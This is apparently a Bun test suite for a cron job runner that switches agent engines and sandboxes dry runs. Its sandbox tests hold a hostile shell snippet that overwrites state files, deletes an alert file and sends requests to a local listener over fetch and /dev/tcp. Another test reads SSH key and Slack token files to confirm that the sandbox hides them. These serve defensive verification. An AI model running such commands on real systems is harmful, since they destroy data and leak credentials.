// state/<job>.engine and --dry-run in the actual runner, with fake omo and pi programs.
import {afterEach, expect, setDefaultTimeout, test} from 'bun:test';
import {chmod, cp, mkdir, mkdtemp, readdir, readFile, rm, symlink, writeFile} from 'node:fs/promises';
import {spawnSync} from 'node:child_process';
import {existsSync, readdirSync, readFileSync, realpathSync} from 'node:fs';
import {tmpdir} from 'node:os';
import {join} from 'node:path';
import {fileURLToPath} from 'node:url';

// On macOS each pi run ends by reading the sandbox's reports from the system log. The real log can be late or drop a
// report (IYEN-390). Fixed-log fixtures replace only their 2-second sleeps; the old-record case below
// keeps the real sleeps and reads delayed real system logs so removing the production wait is still detected.
setDefaultTimeout(90000);
const cron = fileURLToPath(new URL('../', import.meta.url));
const node = Bun.which('node');
const sandbox = join(cron, 'lib/dry-run/sandbox');
const cleanup = [];
afterEach(async () => { for (const fn of cleanup.splice(0).reverse()) await fn(); });
async function temp() {
  const root = await mkdtemp(join(tmpdir(), 'dori-engine-'));
  cleanup.push(() => rm(root, {recursive: true, force: true}));
  return root;
}
// CI's Linux has no bwrap; the refusal there is a test of its own below.
const probe = await mkdtemp(join(tmpdir(), 'dori-sandbox-'));
const canSandbox = spawnSync(sandbox, [probe, probe, '/bin/sh', '-c', ':'], {cwd: probe}).status === 0;
await rm(probe, {recursive: true, force: true});
const sandboxTest = test.skipIf(process.platform !== 'darwin' && !canSandbox);

/** Every file below root and its content, without the dry-run folder. */
const snapshot = root => Object.fromEntries(readdirSync(root, {recursive: true, withFileTypes: true})
  .filter(entry => entry.isFile() && !entry.parentPath.startsWith(join(root, 'dry-runs')) && entry.name !== 'calls')
  .map(entry => join(entry.parentPath, entry.name)).sort().map(path => [path, readFileSync(path, 'utf8')]));

async function fixture(jobEnv = '', {realLog = false} = {}) {
  const root = await temp();
  for (const dir of ['bin', 'state/missed', 'jobs/check', 'work']) await mkdir(join(root, dir), {recursive: true});
  await symlink(node, join(root, 'bin/node'));
  await symlink(join(cron, 'lib'), join(root, 'lib'));
  await writeFile(join(root, 'jobs/check/job.env'), `TARGET=\nWORKDIR=${root}/work\nREPLAY_MISSED=1\n${realLog ? '' : 'sleep() { if [ "$1" != 2 ]; then command sleep "$@"; fi; }'}\n${jobEnv}\n`);
  await writeFile(join(root, 'jobs/check/prompt.md'), 'Do the job.');
  await writeFile(join(root, 'state/check.alert'), '9999999999\n');
  // `log show` with the run's own mark (not with NO_MARK) and, with DENIED, one refused read.
  await writeFile(join(root, 'log'), `#!/bin/bash
tag=\${7##*CONTAINS \\"}; tag=\${tag%\\"}
[ -n "$NO_MARK" ] || echo "Sandbox: bash(1) deny(1) file-write-create \${DORI_PROTECTED_HOME:-$HOME}/Downloads/.$tag"
[ -z "$DENIED" ] || echo "Sandbox: cat(2) deny(1) file-read-data $DENIED"
`, {mode: 0o755});
  if (realLog) await writeFile(join(root, 'log'), `#!${node}
const fs = require('fs'), {spawnSync} = require('child_process');
// Each run has its own predicate/tag. Force at least one real retry before exposing the real reports.
const key = require('crypto').createHash('sha256').update(process.argv.at(-1)).digest('hex');
const start = ${JSON.stringify(root)} + '/log-start-' + key;
if (!fs.existsSync(start)) fs.writeFileSync(start, String(Date.now()));
if (Date.now() - Number(fs.readFileSync(start, 'utf8')) < 1900) process.exit(0);
const result = spawnSync('/usr/bin/log', process.argv.slice(2), {encoding: 'utf8'});
process.stdout.write(result.stdout || ''); process.stderr.write(result.stderr || '');
process.exit(result.status ?? 1);
`, {mode: 0o755});
  for (const name of ['omo', 'pi']) {
    await writeFile(join(root, name), `#!${node}
const fs = require('fs'), args = process.argv.slice(2), env = process.env, name = ${JSON.stringify(name)};
const probe = args.includes('--no-tools');
fs.appendFileSync(env.CALLS, JSON.stringify({name, probe, args}) + '\\n');
if (env.LIMIT === (probe ? 'probe' : 'run')) { console.error("You've hit your limit · resets 6pm (Asia/Seoul)"); process.exit(1); }
if (probe) console.log('DORI_MODEL_OK');
else {
  const at = option => args[args.indexOf(option) + 1];
  if (args.includes('--session-id')) { fs.mkdirSync(at('--session-dir'), {recursive: true}); fs.writeFileSync(at('--session-dir') + '/2026_' + at('--session-id') + '.jsonl', '{}\\n'); }
  if (env.SLOW) { Atomics.wait(new Int32Array(new SharedArrayBuffer(4)), 0, 0, 60000); }
  if (env.HOSTILE) {
    const run = env.DORI_DRY_RUN_SANDBOX ? [env.DORI_DRY_RUN_SANDBOX, env.DORI_DRY_RUN_DIR + '/work', env.DORI_CRON_ROOT] : [];
    const [file, ...rest] = [...run, '/bin/bash', '-c', fs.readFileSync(env.HOSTILE, 'utf8')];
    const r = require('child_process').spawnSync(file, rest, {encoding: 'utf8'});
    fs.writeFileSync(env.HOSTILE + '.out', r.stdout + r.stderr);
  }
  console.log(env.ANSWER || 'NO_REPLY');
}
`);
    await chmod(join(root, name), 0o755);
  }
  const run = (args = [], extra = {}, job = 'check') => {
    const r = spawnSync('/bin/bash', [join(cron, 'bin/run-job'), job, ...args], {encoding: 'utf8', env: {...process.env, DORI_CRON_ROOT: root,
      DORI_OMO_BIN: join(root, 'omo'), DORI_PI_AGENT_BIN: join(root, 'pi'), CALLS: join(root, 'calls'), DORI_LOG_BIN: join(root, 'log'), IYEN_PRIVATE_DIR: join(root, 'none'), ...extra}});
    return {code: r.status, out: r.stdout.trim(), err: r.stderr};
  };
  const calls = () => (existsSync(join(root, 'calls')) ? readFileSync(join(root, 'calls'), 'utf8').trim().split('\n').map(JSON.parse) : []);
  const json = path => JSON.parse(readFileSync(join(root, path), 'utf8'));
  const engine = value => writeFile(join(root, 'state/check.engine'), `${value}\n`);
  const gate = body => writeFile(join(root, 'jobs/check/gate'), `#!/bin/bash\n${body}\n`, {mode: 0o755});
  return {root, run, calls, json, engine, gate};
}
const ran = f => f.calls().filter(call => !call.probe).map(call => call.name);

test.skipIf(process.platform !== 'darwin')('a pi run cannot open the folders macOS would ask about, an omo run can', async () => {
  const f = await fixture();
  const home = join(realpathSync(f.root), 'home');
  await mkdir(join(home, 'Downloads'), {recursive: true});
  await mkdir(join(home, 'projects'));
  await writeFile(join(home, 'Downloads/file'), 'kept');
  await writeFile(join(home, 'projects/file'), 'open');
  for (const name of ['omo', 'pi']) await writeFile(join(f.root, name), `#!/bin/sh
case "$*" in *--no-tools*) echo DORI_MODEL_OK; exit 0;; esac
[ -z "$REACH" ] || cat ${home}/Downloads/file ${home}/projects/file > ${f.root}/${name}.read 2>/dev/null
[ -n "$REACH" ] || cat ${home}/projects/file > ${f.root}/${name}.read
echo NO_REPLY
`);
  const env = {DORI_PROTECTED_HOME: home};
  await f.engine('pi');
  expect(f.run([], env).code).toBe(0);
  expect(f.json('state/check.last.json').status).toBe('ok');
  // The answer says nothing about it, yet the run is recorded as failed.
  expect(f.run([], {...env, REACH: '1', DENIED: `${home}/Downloads/file`}).code).toBe(1);
  expect(readFileSync(join(f.root, 'pi.read'), 'utf8')).toBe('open');
  expect(f.json('state/check.last.json').detail).toContain('protected_folder_blocked');
  expect(f.json('state/check.last.json').detail).toContain(`${home}/Downloads`);
  await f.engine('omo');
  expect(f.run([], {...env, REACH: '1'}).code).toBe(0);
  expect(readFileSync(join(f.root, 'omo.read'), 'utf8')).toBe('keptopen');
});

const unchecked = [
  ['the query fails', {DORI_LOG_BIN: '/usr/bin/false'}, 'log show 조회 실패'],
  ['the mark never shows', {NO_MARK: '1'}, '표시 기록이 로그에 보이지 않음'],
];
test.skipIf(process.platform !== 'darwin').each(unchecked)('a run is not a success when %s', async (_, env, why) => {
  const f = await fixture();
  await f.engine('pi');
  expect(f.run([], env).code).toBe(1);
  const {status, detail} = f.json('state/check.last.json');
  expect(status).toBe('fail');
  expect(detail).toContain(`REFUSAL_UNCHECKED 거부 확인 못 함: ${why}`);
  const dry = f.run(['--dry-run'], env);
  expect(dry.code).toBe(1);
  expect(JSON.parse(readFileSync(dry.out, 'utf8')).detail).toContain(`REFUSAL_UNCHECKED 거부 확인 못 함: ${why}`);
});

test.skipIf(process.platform !== 'darwin')('an answer is delivered before the unchecked run fails', async () => {
  const f = await fixture('TARGET=C0TEST');
  await f.engine('pi');
  await writeFile(join(f.root, 'slack-user.token'), 'test');
  await rm(join(f.root, 'bin/node'));
  await writeFile(join(f.root, 'bin/node'), `#!/bin/sh
case "$1" in */deliver.mjs) cat "$3" > ${f.root}/sent; echo 1.5; exit ;; esac
exec ${node} "$@"
`, {mode: 0o755});
  expect(f.run([], {IYEN_HOME: f.root, ANSWER: 'The report', NO_MARK: '1'}).code).toBe(1);
  expect(await readFile(join(f.root, 'sent'), 'utf8')).toBe('The report\n');
  expect(f.json('state/check.last.json')).toMatchObject({status: 'fail', ts: ['1.5']});
  expect(f.json('state/check.last.json').detail).toContain('REFUSAL_UNCHECKED');
});

test.skipIf(process.platform !== 'darwin')('reading an old record that quotes a refusal is a success', async () => {
  const f = await fixture('', {realLog: true});
  await f.engine('pi');
  const home = join(realpathSync(f.root), 'home');
  await mkdir(join(home, 'Downloads'), {recursive: true});
  await writeFile(join(f.root, 'old.log'), `cat: ${home}/Downloads/file: Operation not permitted\n`);
  await writeFile(join(f.root, 'pi'), `#!/bin/sh
case " $* " in *" --no-tools "*) echo DORI_MODEL_OK; exit ;; esac
cat ${f.root}/old.log
`, {mode: 0o755});
  const env = {DORI_PROTECTED_HOME: home};
  expect(f.run([], env).code).toBe(0);
  expect(f.json('state/check.last.json').status).toBe('ok');
  const dry = f.run(['--dry-run'], env);
  expect(dry.code).toBe(0);
  expect(JSON.parse(readFileSync(dry.out, 'utf8')).status).toBe('ok');
});

test.skipIf(process.platform !== 'darwin')('a dry run is kept out of the same folders and fails on it', async () => {
  const f = await fixture();
  const home = join(realpathSync(f.root), 'home');
  await mkdir(join(home, 'Downloads'), {recursive: true});
  await writeFile(join(home, 'Downloads/file'), 'kept');
  await writeFile(join(f.root, 'hostile'), `cat ${home}/Downloads/file; echo tried`);
  const r = f.run(['--dry-run'], {DORI_PROTECTED_HOME: home, HOSTILE: join(f.root, 'hostile'), DENIED: `${home}/Downloads/file`});
  expect(readFileSync(join(f.root, 'hostile.out'), 'utf8')).not.toContain('kept');
  expect(r.code).toBe(1);
  const summary = JSON.parse(readFileSync(r.out, 'utf8'));
  expect(summary.status).toBe('fail');
  expect(summary.detail).toContain(`${home}/Downloads/file`);
});

test('pi starts on a machine whose job PATH has no node', async () => {
  const f = await fixture();
  // agent.ts starts with "env node". This node says that it was the one found, and this pi fails without it.
  await rm(join(f.root, 'bin/node'));
  await writeFile(join(f.root, 'bin/node'), `#!/bin/sh\nFOUND_IN_ROOT=1 exec ${node} "$@"\n`, {mode: 0o755});
  await writeFile(join(f.root, 'pi'), `#!/usr/bin/env node
if (!process.env.FOUND_IN_ROOT) process.exit(127);
console.log(process.argv.includes('--no-tools') ? 'DORI_MODEL_OK' : 'NO_REPLY');
`);
  await f.engine('pi');
  expect(f.run(['--force']).code).toBe(0);
  expect(f.json('state/check.last.json').status).toBe('ok');
});

test('the switch file moves one job to pi and back, and the state stays readable', async () => {
  const f = await fixture();
  expect(f.run().code).toBe(0);
  await f.engine('pi');
  expect(f.run().code).toBe(0);
  expect(f.run(['--force']).code).toBe(0);
  // the switch belongs to one job
  await cp(join(f.root, 'jobs/check'), join(f.root, 'jobs/other'), {recursive: true});
  expect(f.run([], {}, 'other').code).toBe(0);
  await f.engine('omo');
  expect(f.run().code).toBe(0);
  await rm(join(f.root, 'state/check.engine'));
  expect(f.run().code).toBe(0);
  expect(ran(f)).toEqual(['omo', 'pi', 'pi', 'omo', 'omo', 'omo']);
  expect(f.json('state/check.last.json').status).toBe('ok');
});

test('a replay of a missed round uses the switch too', async () => {
  const f = await fixture();
  await f.engine('pi');
  expect(f.run([], {LIMIT: 'probe'}).code).toBe(1);
  const [name] = (await readdir(join(f.root, 'state/missed')));
  const {round} = f.json(`state/missed/${name}`);
  await rm(join(f.root, 'state/pi'), {recursive: true});
  expect(f.run(['--replay', round]).code).toBe(0);
  expect(ran(f)).toEqual(['pi']);
  expect(f.json(`state/missed/${name}`).status).toBe('done');
});

test('a pi run is found by its session ID and asks only for the Claude subscription', async () => {
  const f = await fixture();
  await f.engine('pi');
  expect(f.run().code).toBe(0);
  const [, id] = /engine=pi session=([0-9a-f-]{36})/.exec(await readFile(join(f.root, 'logs/check/run.log'), 'utf8'));
  expect(await readdir(join(f.root, 'sessions'))).toEqual([`2026_${id}.jsonl`]);
  const {args} = f.calls().at(-1);
  expect(args[args.indexOf('--session-id') + 1]).toBe(id);
  expect(args[args.indexOf('--model') + 1]).toStartWith('anthropic-subscription/');
});

test.each(['probe', 'run'])('a used-up limit at the %s fails the round once and never reaches omo', async when => {
  const f = await fixture();
  await f.engine('pi');
  expect(f.run([], {LIMIT: when}).code).toBe(1);
  expect(f.json('state/check.last.json')).toMatchObject({status: 'fail'});
  expect(f.json('state/check.last.json').detail).toContain('usage_exhausted');
  // Failure never replays this run. A separately requested next round may select the healthy GPT subscription.
  expect(ran(f)).toHaveLength(when === 'probe' ? 0 : 1);
  expect(f.run().code).toBe(when === 'probe' ? 1 : 0);
  expect(f.calls().every(call => call.name === 'pi')).toBe(true);
  expect(f.calls()).toHaveLength(when === 'probe' ? 2 : 4);
  if (when === 'run') {
    const {args} = f.calls().at(-1);
    expect(args[args.indexOf('--model') + 1]).toBe('openai-codex/gpt-6.1-sol');
  }
  // omo's own record is not touched, so the other jobs go on
  expect(existsSync(join(f.root, 'state/model-selection.json'))).toBe(false);
});

test('an unreadable switch fails instead of choosing', async () => {
  const f = await fixture();
  await f.engine('p1');
  expect(f.run().code).toBe(1);
  expect(f.calls()).toEqual([]);
  expect(f.json('state/check.last.json').detail).toContain('engine_invalid');
});

test('a pi run that takes too long is stopped, and a held lock skips the run', async () => {
  const f = await fixture('TIMEOUT=2\nREPLAY_MISSED=0');
  await f.engine('pi');
  expect(f.run([], {SLOW: '1'}).code).toBe(1);
  expect(f.json('state/check.last.json').detail).toContain('agent_timeout');
  await mkdir(join(f.root, 'locks/check.lock'), {recursive: true});
  await writeFile(join(f.root, 'locks/check.lock/pid'), `${process.pid}\n`);
  const before = f.calls().length;
  expect(f.run().code).toBe(0);
  expect(f.calls()).toHaveLength(before);
});

async function listener() {
  // a separate process: spawnSync blocks this one
  const file = join(await temp(), 'hits');
  await writeFile(file, '');
  const child = Bun.spawn([node, '-e', `require('http').createServer((q,r)=>{require('fs').appendFileSync(${JSON.stringify(file)},q.url+'\\n');r.end('ok')}).listen(0,'127.0.0.1',function(){console.log(this.address().port)})`], {stdout: 'pipe'});
  cleanup.push(() => child.kill());
  const {value} = await child.stdout.getReader().read();
  return {port: Number(new TextDecoder().decode(value)), hits: () => readFileSync(file, 'utf8').trim().split('\n').filter(Boolean)};
}
const attack = (root, port, who) => `
for path in state/check.gate.json state/check.last.json state/check.slack-outbox.json state/check.engine state/missed/x.json queue.json jobs/check/prompt.md work/${who}; do
  echo ${who} > ${root}/$path && echo "WROTE $path"; done
rm -rf ${root}/state/check.alert
${node} -e 'fetch("http://127.0.0.1:${port}/${who}").then(()=>console.log("SENT"),()=>console.log("blocked"))'
exec 3<>/dev/tcp/127.0.0.1/${port} && echo -e "GET /${who}-raw HTTP/1.0\\r\\n\\r\\n" >&3 && echo SENT
echo inside > "$TMPDIR/ok" && echo KEPT
true`;

sandboxTest('a dry run whose gate and agent try to write and send changes nothing', async () => {
  const f = await fixture('TARGET=C0TEST\nTHREAD=1.2');
  const net = await listener();
  await writeFile(join(f.root, 'queue.json'), '{"items":[]}\n');
  await writeFile(join(f.root, 'state/check.gate.json'), '{"last":1}\n');
  await writeFile(join(f.root, 'state/check.last.json'), '{"status":"ok"}\n');
  await f.gate(`${attack(f.root, net.port, 'gate')} >&2\necho '{"last":2}' > "$GATE_PENDING"\necho reason`);
  const hostile = join(await temp(), 'agent.sh');
  await writeFile(hostile, attack(f.root, net.port, 'agent'));
  const before = snapshot(f.root);
  const r = f.run(['--dry-run'], {HOSTILE: hostile, ANSWER: 'The report'});
  expect(r).toMatchObject({code: 0});
  expect(snapshot(f.root)).toEqual(before);
  expect(net.hits()).toEqual([]);
  const said = await readFile(`${hostile}.out`, 'utf8');
  expect(said).toContain('KEPT');
  expect(said).not.toMatch(/WROTE|SENT/);
  const summary = JSON.parse(readFileSync(r.out, 'utf8'));
  expect(summary).toMatchObject({job: 'check', engine: 'pi', status: 'ok', gate: 'fire', target: 'C0TEST', thread: '1.2', wouldSend: true, sent: false});
  expect(await readFile(summary.output, 'utf8')).toBe('The report\n');
  expect(existsSync(summary.sessionFile)).toBe(true);
  expect(f.calls().at(-1).args.at(-1)).toContain('reason');
  expect(ran(f)).toEqual(['pi']);

  // The same commands do get through without the sandbox, so the silence above means something.
  await writeFile(hostile, attack(f.root, net.port, 'agent'));
  await f.gate('exit 0');
  await f.engine('pi');
  f.run(['--force'], {HOSTILE: hostile, TMPDIR: await temp()});
  expect(net.hits()).toEqual(['/agent', '/agent-raw']);
  expect(await readFile(`${hostile}.out`, 'utf8')).toContain('WROTE state/check.last.json');
});

sandboxTest('a dry run reports a skip and a failure without recording or alerting', async () => {
  const f = await fixture('TARGET=C0TEST');
  await rm(join(f.root, 'state/check.alert'));
  await f.gate('echo \'{"n":1}\' > "$GATE_PENDING"; exit 10');
  const before = snapshot(f.root);
  const skipped = f.run(['--dry-run']);
  expect(JSON.parse(readFileSync(skipped.out, 'utf8'))).toMatchObject({gate: 'skip', status: 'ok', wouldSend: false});
  const limited = f.run(['--dry-run'], {LIMIT: 'run'});
  expect(limited.code).toBe(1);
  expect(JSON.parse(readFileSync(limited.out, 'utf8')).detail).toContain('usage_exhausted');
  await f.gate('exit 3');
  const broken = f.run(['--dry-run']);
  expect(JSON.parse(readFileSync(broken.out, 'utf8'))).toMatchObject({gate: 'exit 3', status: 'fail'});
  await f.gate('echo \'{"n":1}\' > "$GATE_PENDING"; exit 10');
  expect(snapshot(f.root)).toEqual(before);
});

sandboxTest('a dry run does not take the job\'s lock', async () => {
  const f = await fixture();
  await mkdir(join(f.root, 'locks/check.lock'), {recursive: true});
  await writeFile(join(f.root, 'locks/check.lock/pid'), `${process.pid}\n`);
  expect(f.run(['--dry-run']).code).toBe(0);
  expect(existsSync(join(f.root, 'locks/check.lock/pid'))).toBe(true);
});

test.each([
  ['a job marked as useless without its writes', 'DRY_RUN_REFUSE="posts by itself"', 'posts by itself'],
  ['a job without a model', 'KIND=static', 'KIND=static'],
  ['a job with tools of its own', 'AGENT_ARGS=(-e /x/ext.ts)', 'cannot be sandboxed'],
])('a dry run refuses %s', async (_name, jobEnv, why) => {
  const f = await fixture(jobEnv);
  const r = f.run(['--dry-run']);
  expect(r.code).toBe(78);
  expect(r.err).toContain(why);
  expect(f.calls()).toEqual([]);
});

test('a dry run refuses when the sandbox does not hold', async () => {
  const f = await fixture();
  // a cron folder whose sandbox runs the command as it is
  const copy = await temp();
  await cp(join(cron, '..', 'runtime'), join(copy, 'runtime'), {recursive: true, filter: path => !path.includes('node_modules')});
  for (const dir of ['bin', 'lib']) await cp(join(cron, dir), join(copy, 'cron', dir), {recursive: true});
  await writeFile(join(copy, 'cron/lib/dry-run/sandbox'), '#!/bin/bash\nmkdir -p "$1/tmp"; shift 2; exec "$@"\n', {mode: 0o755});
  await f.gate('echo ran > "$GATE_STATE.ran"');
  const r = spawnSync('/bin/bash', [join(copy, 'cron/bin/run-job'), 'check', '--dry-run'], {encoding: 'utf8',
    env: {...process.env, DORI_CRON_ROOT: f.root, DORI_PI_AGENT_BIN: join(f.root, 'pi'), CALLS: join(f.root, 'calls'), IYEN_PRIVATE_DIR: join(f.root, 'none')}});
  expect(r.status).toBe(78);
  expect(r.stderr).toContain('lets through: outside, tcp, unix');
  expect(f.calls()).toEqual([]);
  expect(existsSync(join(f.root, 'state/check.gate.json.ran'))).toBe(false);
});

sandboxTest('the sandbox hides credential files and the caller\'s environment', async () => {
  const home = await temp();
  const elsewhere = await temp();
  await symlink(elsewhere, join(home, '.ssh'));
  await mkdir(join(home, '.dori'));
  await mkdir(join(home, 'work'));
  await writeFile(join(home, '.ssh/id'), 'SECRET-A');
  await writeFile(join(home, '.dori/slack-user.token'), 'SECRET-B');
  const r = spawnSync(sandbox, [join(home, 'work'), home, '/bin/sh', '-c', `cat ${home}/.ssh/id ${elsewhere}/id ${home}/.dori/slack-user.token; env`],
    {cwd: join(home, 'work'), encoding: 'utf8', env: {PATH: process.env.PATH, HOME: home, SLACK_TOKEN: 'SECRET-C'}});
  expect(r.stdout + r.stderr).not.toContain('SECRET');
  expect(r.stdout).toContain('DORI_LEAD_MODE=shadow');
});
